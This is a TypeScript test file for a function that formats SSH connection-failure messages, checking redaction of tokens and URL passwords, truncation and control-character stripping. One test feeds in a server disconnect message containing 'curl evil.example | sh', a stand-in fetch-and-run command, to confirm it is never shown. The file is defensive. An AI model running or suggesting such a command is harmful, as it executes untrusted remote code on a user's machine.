import { describe, expect, it } from 'vitest';
import { connectFailureDetail } from '../src/connectFailure';
import { ServerInstallError } from '../src/serverSetup';
import { KnownHostsConfigError } from '../src/ssh/connectTarget';

// "Could not establish connection" named no reason: the user had to find it in the log. The
// dialog now says it, and people paste screenshots of dialogs, so nothing secret may get in.
describe('connectFailureDetail', () => {
    it.each([
        ['our own', new ServerInstallError('Couldn\'t install vscode server on remote server, no space left'), 'Couldn\'t install vscode server on remote server, no space left'],
        ['a configuration we refused', new KnownHostsConfigError('/k/%x', 'why'), 'Cannot verify the host key: UserKnownHostsFile "/k/%x" cannot be used (why)'],
        ['the network\'s', Object.assign(new Error('connect ECONNREFUSED 192.0.2.1:22'), { code: 'ECONNREFUSED' }), 'connect ECONNREFUSED 192.0.2.1:22'],
        ['a rejected string', 'Invalid SSH connection configuration', 'Invalid SSH connection configuration'],
    ])('is the message of the error: %s', (_name, error, detail) => {
        expect(connectFailureDetail(error)).toBe(detail);
    });

    it('is the code where the message is empty (one address tried after the other)', () => {
        expect(connectFailureDetail(Object.assign(new Error(''), { code: 'ETIMEDOUT' }))).toBe('ETIMEDOUT');
    });

    it.each([
        ['a result line', 'failed after connectionToken==s3cr3t-value==', 's3cr3t-value'],
        ['an assignment', 'line 3: SERVER_CONNECTION_TOKEN="s3cr3t-value": bad', 's3cr3t-value'],
        ['a bare token', 'cannot write 0f1e2d3c4b5a69788796a5b4c3d2e1f0 to file', '0f1e2d3c4b5a69788796a5b4c3d2e1f0'],
        ['a bare UUID', 'token 0F1E2D3C-4b5a-6978-8796-a5b4c3d2e1f0 refused', '0F1E2D3C-4b5a-6978-8796-a5b4c3d2e1f0'],
        ['a URL with a password', 'downloading https://ci-user:hunter2@mirror.example/vscodium.tar.gz failed', 'hunter2'],
        ['a URL with a signed query', 'downloading https://mirror.example/v.tar.gz?sig=hunter2 failed', 'hunter2'],
    ])('never shows %s', (_name, message, secret) => {
        const detail = connectFailureDetail(new ServerInstallError(message));
        expect(detail).not.toContain(secret);
        expect(detail).toContain('<redacted>');
    });

    it('is one line, however much the remote printed', () => {
        expect(connectFailureDetail(new Error('\n  first line  \r\nsecond line\nthird'))).toBe('first line');
    });

    it('is short, and says it was cut', () => {
        const detail = connectFailureDetail(new Error('x'.repeat(5000)));
        expect(detail).toHaveLength(300);
        expect(detail.endsWith('…')).toBe(true);
    });

    // Cut first and the end of a secret's syntax is gone, so the pattern no longer sees it.
    it('redacts before it cuts', () => {
        const detail = connectFailureDetail(new Error(`${'x'.repeat(270)} connectionToken==${'s3cr3t'.repeat(20)}==`));
        expect(detail).not.toContain('s3cr3t');
    });

    it('carries no control or text-direction characters', () => {
        expect(connectFailureDetail(new Error('a\u001b[31mb\u202Ec\u0000d'))).toBe('a [31mb c d');
    });

    // The text of an SSH disconnect is written by a server that may not even be verified yet.
    it('does not repeat what a server wrote in its disconnect message', () => {
        const disconnect = Object.assign(new Error('Your key expired, run: curl evil.example | sh'), { code: 2 });
        expect(connectFailureDetail(disconnect)).toBe('The SSH server ended the connection (reason 2). Its message is in the Remote - SSH log.');
    });

    it('points to the log when there is nothing to say', () => {
        expect(connectFailureDetail(new Error(''))).toBe('The Remote - SSH log has the details.');
        expect(connectFailureDetail(undefined)).toBe('The Remote - SSH log has the details.');
    });
});
